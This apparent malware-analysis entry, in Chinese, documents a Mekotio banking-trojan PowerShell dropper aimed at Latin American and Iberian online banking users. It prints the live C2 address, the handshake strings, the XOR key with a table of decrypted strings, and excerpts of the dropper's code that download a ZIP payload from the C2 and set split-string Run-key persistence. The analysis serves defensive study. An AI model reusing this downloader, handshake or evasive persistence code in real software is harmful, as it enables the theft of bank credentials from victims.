# [sample] Mekotio 拉美银行覆盖木马 PowerShell 投放器样本（172.104.150.66.ps1 · TCP 暗号握手与 Run 键拆分持久化 · 66d759c9）

* **攻击类型**：其他用户行为诱骗（Windows PowerShell 银行木马二阶段投放器与随机目录注册表持久化 / Banker Dropper） · 依托拉美常见税务、电子发票或航旅通知投递触发执行，内置 50 字节密钥驱动的十六进制差分 XOR 解密函数动态还原主控 IP `172.104.150.66` 与 WMI 杀软探测查询，通过 `ipinfo.io` 地理测绘并在 TCP `8901` 端口与服务端完成 `"CAEIDAH_DOMU"` / `"EIAD_VEAD"` 暗号握手获取目标压缩包名，下载解压启动后以 `.lnk` 快捷方式配合拆拼注册表 `Run` 键持久化
* **活跃时间与地区**：2024-10-30 首次捕获（MalwareBazaar 归档） · 面向拉美与伊比利亚地区（原档案指明巴西、智利、墨西哥与西班牙网银目标，脚本内含多处葡萄牙语开发者注释与 `/arquivados3/` 路径，情报标签含 `LATAMAirlines`）；具体发案量、感染规模与涉案金额未在公开样本档案中披露
* **涉事软件与样本**：
  * **投放器脚本**：`172.104.150.66.ps1`（原档案记录原始文件名；10,678 字节明文与十六进制加密字符串混合 PowerShell 脚本）
  * **恶意家族与归属标签**：`Mekotio`（拉美四大银行覆盖木马家族之一，`Mekotio-LATAM-Banker`；MalwareBazaar 归档标签：`LATAMAirlines, Mekotio, ps1`）
  * **C2 与外部侦察端点（已去活）**：十六进制解密还原的 C2 主控地址 `172[.]104[.]150[.]66`（TCP 握手端口 `8901`；HTTP ZIP 下载模板 `hxxp://172[.]104[.]150[.]66/arquivados3/<服务端下发ZIP文件名>`）；公网 IP 与国家码探测端点 `hxxp://ipinfo[.]io/json`
  * **落地目录与持久化组件**：防重入日期标记文件 `%LOCALAPPDATA%\<ddMM>`（记录随机安装目录路径及 `.exe` 全路径）；随机 9 位字母数字安装目录 `%LOCALAPPDATA%\<9位随机字符>\`；快捷方式 `%LOCALAPPDATA%\<5位随机字符>.lnk`；注册表启动项 `HKCU:\Software\Microsoft\Windows\CurrentVersion\Run\<5位随机键名>`
  * **SHA-256**：`66d759c91948effc1d28df8606d3c8e97df5eb135392562ab455bc2ce5d4eab1`
  * **本地样本总库**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Mekotio-LATAM-Banker_66d759c91948_66d759c91948effc1d28df8606d3c8e97df5eb135392562ab455bc2ce5d4eab1.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Mekotio-LATAM-Banker_66d759c91948effc.ps1`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：借税务发票或航旅主题投递触发执行并建立随机安装沙盒

* **行为序列与强迫交互**：
  1. 依据原档案与 MalwareBazaar 归档标签（`LATAMAirlines, Mekotio, ps1`），攻击者通过拉美地区常见的假税务通知、电子发票或航旅单据附件链条诱导终端执行 PowerShell 投放器 `172.104.150.66.ps1`（10,678 字节）。
  2. 脚本启动后先检查 `%LOCALAPPDATA%\$(ddMM)`（以当日月日格式命名的日期标记文件）是否已存在：若存在说明当日已执行过感染则直接跳过；否则创建该标记文件，调用自定义随机字符串生成器 `PtV0gzDzDt 9` 在 `%LOCALAPPDATA%` 下生成 9 位随机大小写字母数字目录名，创建目录并将完整路径写入标记文件。
* **真实诱骗原话 / 界面文案**：原文未披露前置邮件或网页诱导话术（该 `.ps1` 脚本本身全程在后台运行，未内置密码输入框或提示弹窗）。

#### 阶段 2：解密 C2 与杀软探测指令并经 `ipinfo.io` 测绘后完成 TCP 暗号握手

* **行为序列与强迫交互**：
  1. 脚本利用内嵌解密函数 `pFIP9G11VW`（以 50 字节硬编码密钥对十六进制串执行逐字节 XOR 与前字节差分减法），在运行期动态还原出主控 IP `172.104.150.66`（密文 `"BCD84639290C086FD946385BDF53C8"`）及安全软件 WMI 查询语句 `root\SecurityCenter2` / `SELECT * FROM AntiVirusProduct`。
  2. 函数 `rjl3r9TTy0` 与 `rgOvFkSrD9` 分别采集终端计算机名、当前用户名、操作系统版本（`Win32_OperatingSystem`）、本地杀软名称，以及请求 `http://ipinfo.io/json` 获取的受害者出口公网 IP 与国家码。
  3. 随后函数 `WBIbLw8lOe` 通过 `System.Net.Sockets.TcpClient` 连接 `172.104.150.66:8901`，将时间戳与主机指纹以 `|` 拼接发送至服务端；校验服务端返回握手暗号 `"CAEIDAH_DOMU"` 后回传 `"EIAD_VEAD"`，再接收服务端下发的 `"ZIP_FILE:<目标压缩包名>"` 指令。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：从 `/arquivados3/` 下载远程压缩包并借助 `Shell.Application` 解包运行

* **行为序列与强迫交互**：
  1. 收到压缩包文件名后，脚本按葡语路径模板 `http://172.104.150.66/arquivados3/<文件名>` 调用 `System.Net.WebClient.DownloadFile` 下载载荷包至前述 9 位随机目录。
  2. 脚本调用 COM 对象 `shell.application` 的 `NameSpace().copyhere()` 自动遍历解包，统计同前缀文件名组并在匹配组中优先选取 `.exe`（若无显式 `.exe` 扩展名则选取体积最大文件并将其主文件名拼上 `.exe`），并将最终可执行文件路径追加记录至日期标记文件。
  3. 接着解密调用 `"New-Object"` 与 `"WScript.Shell"`，在 `%LOCALAPPDATA%` 根目录创建指向该载荷 `.exe` 的随机 5 字符快捷方式（`.lnk`），同时立即通过 `Start-Process` 启动落盘可执行体。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：拆拼注册表 `Run` 键持久化并加载桌面网银全屏覆盖木马

* **行为序列与强迫交互**：
  1. 为规避静态关键字规则检测自启动配置，脚本将注册表路径拆成 5 段拼接（`'HK' + 'CU:' + '\Soft' + 'ware\Microsoft' + '\Windows\CurrentVersion\Run'`），并将随机 5 位键名通过 `.Substring(0, 2)` 与 `.Substring(2)` 重新合并，调用 `Set-ItemProperty` 将前述 `.lnk` 快捷方式写入当前用户开机自启项。
  2. 依据原档案及 `Mekotio` 银行木马家族行为特征，远端下发并启动的二阶段可执行体常驻后台监控浏览器访问，在受害者登录巴西、智利、墨西哥或西班牙网银页面时弹出高仿全屏覆盖界面套取网银凭据与动态口令卡坐标，并劫持剪贴板比特币收款地址（注：本本地样本仅归档首跳 `.ps1` 投放器，二阶段银行覆盖二进制载荷需从远端下载包进一步分析）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（高仿网银覆盖页面由远端下载的二阶段可执行程序加载，未硬编码于此 `.ps1` 文件中）。

---

### 真实样本静态逆向与代码对抗特征

* **葡语开发者痕迹与十六进制差分 XOR 密文还原表（实测解码自 `66d759c9...ps1`，10,678 字节）**：
  * 脚本代码保留原汁原味的葡萄牙语注释（如 `# Partes da chave em formato hexadecimal`、`# Dicionário para armazenar os dados de geolocalização`、`# Função auxiliar para verificar se o valor está na lista de exclusões`）。
  * 内置解密器 `pFIP9G11VW` 组装 7 段十六进制字节生成 50 字节密钥 `5VANV4SDMC3VEAFR8S2M3M9U6WRH3P7FDD9T9Q10IAG5WZJ5K5`；全部 10 组加密字符串经算法静态完整解码如下：

| 脚本密文（Hex） | 静态解密明文 | 用途 |
| :--- | :--- | :--- |
| `BCD84639290C086FD946385BDF53C8` | `172.104.150.66` | TCP 8901 握手与 HTTP 下载主控 IP |
| `20A741F128D21224C374A53CE62529C865E114B4AB` | `root\SecurityCenter2` | WMI 安全中心命名空间 |
| `DB1A0914170C54271578FD63E477D65E9E2BC72CD878A02D28AC4BFD3BAD72` | `SELECT * FROM AntiVirusProduct` | 杀毒软件枚举查询语句 |
| `35B670D17DBD063CF62DDC6182E70D34FA58E86F99CEB1` | `No antivirus detected.` | 无杀软提示回传值 |
| `3CA445E70426BF8C45F959F80839EA1225A35A48E460993AE579BC609B88A127CB7FB51A2F9A55F554CB` | `Unable to retrieve antivirus information.` | WMI 异常回退提示 |
| `BADD15CC7C` / `B3D417C47E` | `.exe` / `.lnk` | 载荷与持久化快捷方式扩展名 |
| `E50130E65AFF5693BC6DA2` / `66888DB16A85C165D7668DC178A1` | `New-Object` / `WScript.Shell` | 动态构建快捷方式 COM 命令 |

* **核心 TCP 暗号握手、压缩包下载与拆拼 `Run` 键持久化代码（摘自本地 `.ps1` 实样）**：

```powershell
# 1. TCP 8901 握手暗号与葡语 /arquivados3/ 载荷下载
$amhJ9yLqMX = New-Object System.Net.Sockets.TcpClient($serverAddress, $port) # 172.104.150.66:8901
...
$sCLAzcQj09 = "$((Get-Date).ToString('dd/MM/yyyy HH:mm:ss')) | $J1KxdXedhN | $bG2V1ftR45 | $ZXsfpswwrf | $qHepEIEi7O | $dztote1aIP | $XZmSRzFjKf"
$Ai7o8Fpqd5.WriteLine($sCLAzcQj09)
$response = $dDDj5ztDRh.ReadLine()
if ($response -eq "CAEIDAH_DOMU") {
    $Ai7o8Fpqd5.WriteLine("EIAD_VEAD")
    $GqklAmVc8z = $dDDj5ztDRh.ReadLine()
    if ($GqklAmVc8z -like "ZIP_FILE:*") {
        $GqklAmVc8z = $GqklAmVc8z -replace "ZIP_FILE:", ""
        $ZnoZrHCzhk = "http://$httpServerAddress/arquivados3/$GqklAmVc8z"
        $cJP0ln1wQH.DownloadFile($ZnoZrHCzhk, $global:destinationFilePath)
    }
}

# 2. 注册表 Run 路径分段拼接与随机键名 Substring 持久化
$Hue0l7o9Qu = 'HK'; $PrT7eXxHZn = 'CU:'; $i1pCOsRsIo = '\Soft'
$xTtBEpJT0A = 'ware\Microsoft'; $vKzyfCKoq0 = '\Windows\CurrentVersion\Run'
$HlZns6gnnl = $Hue0l7o9Qu + $PrT7eXxHZn + $i1pCOsRsIo + $xTtBEpJT0A + $vKzyfCKoq0
$hg8gqk7NbAPart1 = $hg8gqk7NbA.Substring(0, 2)
$hg8gqk7NbAPart2 = $hg8gqk7NbA.Substring(2)
Set-ItemProperty $HlZns6gnnl ($hg8gqk7NbAPart1 + $hg8gqk7NbAPart2) $h6N3CKI6vH
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇依据原有样本档案及本地实样 `Mekotio-LATAM-Banker_66d759c91948effc.ps1` 静态解密整理）
* **真实下载样本**：
  * **MalwareBazaar 样本归档**：[https://bazaar.abuse.ch/sample/66d759c91948effc1d28df8606d3c8e97df5eb135392562ab455bc2ce5d4eab1/](https://bazaar.abuse.ch/sample/66d759c91948effc1d28df8606d3c8e97df5eb135392562ab455bc2ce5d4eab1/)（来源池：`live_malwarebazaar`；原档案记录交付名 `172.104.150.66.ps1`）
  * **SHA-256**：`66d759c91948effc1d28df8606d3c8e97df5eb135392562ab455bc2ce5d4eab1`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Mekotio-LATAM-Banker_66d759c91948_66d759c91948effc1d28df8606d3c8e97df5eb135392562ab455bc2ce5d4eab1.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Mekotio-LATAM-Banker_66d759c91948effc.ps1`
  * **关联本地历史归档路径**：[66d759c91948effc1d28df8606d3c8e97df5eb135392562ab455bc2ce5d4eab1.ps1](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/66d759c91948effc/66d759c91948effc1d28df8606d3c8e97df5eb135392562ab455bc2ce5d4eab1.ps1)；[66d759c91948effc1d28df8606d3c8e97df5eb135392562ab455bc2ce5d4eab1.zip](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/66d759c91948effc/66d759c91948effc1d28df8606d3c8e97df5eb135392562ab455bc2ce5d4eab1.zip)
